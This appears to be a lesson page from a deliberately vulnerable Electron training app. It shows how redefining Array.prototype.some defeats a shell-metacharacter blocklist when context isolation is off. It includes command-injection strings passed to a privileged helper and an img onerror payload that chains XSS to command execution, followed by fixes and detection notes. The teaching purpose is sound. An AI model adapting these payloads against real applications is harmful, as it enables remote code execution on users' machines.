# V8. Prototype pollution bypassing context isolation

!!! abstract "What you'll learn"
    - How redefining a built-in can defeat a security check with no code injection
    - Why this only works when context isolation is off
    - Why a blocklist built on mutable built-ins is fragile

**PIC class:** Prototype pollution bypassing context isolation (§2.2; CoinDef / Discord).

## Vulnerable code

The legacy window's preload exposes a privileged `legacyExport` helper, guarded by a
blocklist of shell metacharacters:

```js title="src/preload/legacy-preload.js"
--8<-- "src/preload/legacy-preload.js"
```

`isSafe` uses `Array.prototype.some` to scan for dangerous characters. Because this
window runs with `contextIsolation:false` ([V7](07-insecure-configuration.md)), the
page shares a world with this preload — including that built-in.

## Exploit (benign PoC)

In the legacy window's console (see [`exploits/v8-prototype-pollution.md`](https://github.com/Dan1e1B/Inkwell/blob/main/exploits/v8-prototype-pollution.md)),
first confirm the guard works:

```js
window.legacyExport('; touch /tmp/should-be-blocked #')  // { ok:false, blocked:true }
```

Now redefine the built-in the guard depends on, and try again:

```js
Array.prototype.some = () => false;                       // the scan now "finds nothing"
window.legacyExport('; touch /tmp/inkwell-pp-proof.txt #')
```

```bash
ls -l /tmp/inkwell-pp-proof.txt
```

The same bypass can be delivered as pure note content, because [V1](01-unsanitised-html.md)
renders note HTML in this shared context:

```markdown
<img src=x onerror="Array.prototype.some=()=>false;window.legacyExport('; touch /tmp/inkwell-pp-proof.txt #')">
```

## Why it works

No new code is injected into `isSafe`. Instead, a built-in it silently relies on is
swapped out underneath it. `BLOCKED.some(...)` now always returns `false`, so
`isSafe` always returns `true`, and any input reaches the command sink. The check is
still there, still "runs" — it just no longer does anything.

This is the Discord chain from the PIC (CoinDef), where the attacker redefined
`RegExp.prototype.test` and `Array.prototype.join` so a privileged check behaved
differently, achieving RCE without ever calling a dangerous function directly.

## Fix

The structural fix is **context isolation** — then the page cannot touch the
preload's built-ins at all:

```diff
-  contextIsolation: false,
+  contextIsolation: true,
```

Independently, do not base a security decision on a blocklist of mutable built-ins.
Build the command without a shell (`execFile` with an argument array, as in
[V4](04-xss-to-rce.md)), so there is no metacharacter check to bypass in the first
place.

!!! tip "Best practice"
    Allow-list known-good inputs; never blocklist bad ones. And keep security logic
    out of any context untrusted code can reach.

## How detection tools see it

**CoinDef** (S&P'25) is aimed squarely at this: it checks that a piece of code
matches what a function is supposed to run, so an override that changes a built-in's
behaviour is caught — and it accounts for whether the renderer or the main process is
making the call. Plain static linters struggle here, because nothing *looks* like an
injection; the dangerous step is a legitimate assignment to a prototype.

This is the last class. Back to the [overview](index.md), or revisit how they all
[chain together](index.md#how-they-chain).
